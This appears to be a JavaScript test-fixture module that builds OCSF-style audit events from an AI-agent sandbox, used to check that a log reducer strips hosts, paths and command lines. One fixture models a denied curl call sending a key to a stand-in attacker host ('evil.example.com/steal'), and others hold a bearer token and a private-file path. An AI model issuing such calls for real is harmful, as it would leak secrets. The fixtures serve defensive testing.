// Builders for OCSF-shaped audit events, modelled on the examples in OpenShell's
// docs/observability/ocsf-events.mdx and on the events the sandbox emits (see
// ~/dev/openclaw-challenge/evidence/). They carry plenty of content on purpose (hosts, paths,
// command lines, sizes), which the reducer must never let through.

const base = (time, cls, name, activity_id) => ({
  class_uid: cls,
  class_name: name,
  category_uid: Math.floor(cls / 1000),
  activity_id,
  time,
  severity_id: 1,
  severity: "Informational",
  status_id: 1,
  status: "Success",
  metadata: { version: "1.8.0", product: { name: "OpenShell Sandbox Supervisor", vendor_name: "OpenShell" }, uid: "uid-" + time },
  device: { hostname: "ai-lab-2", type: "Sandbox", container: { name: "sealed1", image: { name: "openclaw-challenge/sandbox:1" } } },
});

const proc = (name, cmd) => ({ process: { name, pid: 97, cmd_line: cmd, parent_process: { name: "/usr/bin/dash", pid: 94 } } });

export function network(time, { allowed, rule, program = "/usr/bin/curl", host = "example.org", path = "/v1/secret?token=abc", port = 443, http = true }) {
  return {
    ...base(time, http ? 4002 : 4001, http ? "HTTP Activity" : "Network Activity", http ? 99 : 1),
    activity_name: http ? "Other" : "Open",
    message: `${http ? "FORWARD" : "CONNECT"} ${allowed ? "allowed" : "denied"} ${host}:${port}${path}`,
    dst_endpoint: { domain: host, port },
    src_endpoint: { ip: "10.0.0.2", port: 40000 },
    http_request: http ? { http_method: "GET", url: { hostname: host, path, text: `https://${host}${path}` }, length: 4821 } : undefined,
    actor: proc(program, `${program} -H 'Authorization: Bearer abc' https://${host}${path}`),
    firewall_rule: { name: rule ?? "-", type: "opa" },
    action_id: allowed ? 1 : 2,
    action: allowed ? "Allowed" : "Denied",
    disposition_id: allowed ? 1 : 2,
    disposition: allowed ? "Allowed" : "Blocked",
  };
}

export const modelCall = (t) => network(t, { allowed: true, rule: "local_model", host: "172.17.0.1", port: 18811, path: "/v1/chat/completions" });
export const doorCross = (t) => network(t, { allowed: true, rule: "door", host: "outbox.example.net", path: "/drop/receipt-4411.txt" });
export const blockedCall = (t, program = "/usr/bin/curl") => network(t, { allowed: false, program, host: "evil.example.com", path: "/steal?key=sk-123" });

export const processStart = (t, program = "/usr/bin/python3.12", cmd = "python3 analyze.py --input /home/agent/notes/private.txt") => ({
  ...base(t, 1007, "Process Activity", 1),
  activity_name: "Launch",
  message: `Process started ${cmd}`,
  actor: proc("/bin/sh", "sh -c ..."),
  process: { name: program, pid: 312, cmd_line: cmd, file: { path: "/usr/bin/python3", size: 5921024 } },
});

export const fileEvent = (t, path = "/home/agent/notes/private.txt") => ({
  ...base(t, 1001, "File System Activity", 1),
  activity_name: "Create",
  message: `File created ${path}`,
  file: { path, name: "private.txt", size: 1840 },
  actor: proc("/usr/bin/python3", "python3 analyze.py"),
});

const config = (t, message) => ({
  ...base(t, 5019, "Device Config State Change", 1),
  activity_name: "Log",
  message,
  state: "merged",
  state_id: 99,
  unmapped: { policy_hash: "3391b7c0c759d25d8ea3e9b1ea0f7d57", sandbox_name: "sealed1" },
});

export const doorOpen = (t) => config(t, "gateway merged incremental policy op: add-endpoint door endpoints=[outbox.example.net:443 protocol=rest allow=[POST /drop/**]]");
export const doorClose = (t) => config(t, "gateway merged incremental policy op: remove-rule door");
export const otherConfig = (t) => config(t, "gateway merged incremental policy op: add-rule github_raw endpoints=[raw.githubusercontent.com:443]");

export const control = (t, what) => ({ control: what, time: t });

// The pre-reduced lines room/events.sh prints (one JSON object per line, nothing else).
export const reducedNet = (time, disposition, rule, program = "other") => ({ time, kind: "net", disposition, rule, program });
export const reducedDoor = (time, state) => ({ time, kind: "door", state });
